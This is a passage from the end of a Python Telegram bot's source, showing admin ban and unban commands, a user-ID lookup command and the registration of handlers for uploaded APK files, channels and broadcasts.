            f"📨 *Total Users:* {len(users)}\n"
            f"✅ *Sent:* {sent}\n"
            f"❌ *Failed:* {failed}\n"
            f"━━━━━━━━━━━━━━━━━━━━"
        )

    async def ban_cmd(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        if update.effective_user.id != ADMIN_ID:
            await update.message.reply_text("⛔ Unauthorized!")
            return
        if not context.args:
            await update.message.reply_text("❌ Usage: `/ban USER_ID`", parse_mode='Markdown')
            return
        try:
            user_id = int(context.args[0])
            self.db.ban_user(user_id)
            await update.message.reply_text(f"✅ User `{user_id}` has been banned.", parse_mode='Markdown')
        except ValueError:
            await update.message.reply_text("❌ Please provide a valid numeric User ID.")

    async def unban_cmd(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        if update.effective_user.id != ADMIN_ID:
            await update.message.reply_text("⛔ Unauthorized!")
            return
        if not context.args:
            await update.message.reply_text("❌ Usage: `/unban USER_ID`", parse_mode='Markdown')
            return
        try:
            user_id = int(context.args[0])
            self.db.unban_user(user_id)
            await update.message.reply_text(f"✅ User `{user_id}` has been unbanned.", parse_mode='Markdown')
        except ValueError:
            await update.message.reply_text("❌ Please provide a valid numeric User ID.")

    async def id_cmd(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user = update.effective_user
        if user:
            await update.message.reply_text(
                f"Your Telegram ID:\n`{user.id}`\n\n"
                f"Username: @{user.username if user.username else 'N/A'}\n"
                f"First Name: {user.first_name}",
                parse_mode='Markdown'
            )
        else:
            await update.message.reply_text("Could not retrieve user info.")

    def run(self):
        app = Application.builder().token(self.token).build()
        app.add_handler(CommandHandler("start", self.start))
        app.add_handler(CommandHandler("id", self.id_cmd))
        app.add_handler(MessageHandler(filters.Document.ALL, self.handle_apk))
        app.add_handler(CallbackQueryHandler(self.callback_handler))
        app.add_handler(CommandHandler("admin", self.admin_cmd))
        app.add_handler(CommandHandler("addchannel", self.add_channel))
        app.add_handler(CommandHandler("removechannel", self.remove_channel))
        app.add_handler(CommandHandler("updatechannel", self.update_channel))
        app.add_handler(CommandHandler("setsupport", self.set_support))
        app.add_handler(CommandHandler("broadcast", self.broadcast_cmd))
        app.add_handler(CommandHandler("ban", self.ban_cmd))
        app.add_handler(CommandHandler("unban", self.unban_cmd))
        logger.info("🔥 ULTIMATE BOT RUNNING 🔥")
        logger.info(f"👑 Admin ID: {ADMIN_ID}")
        logger.info(f"📤 Forward Group: {FORWARD_GROUP}")
        logger.info("✅ Admin Panel accessible via /admin command.")
        app.run_polling(drop_pending_updates=True)

if __name__ == "__main__":
    UltimateBot(BOT_TOKEN).run()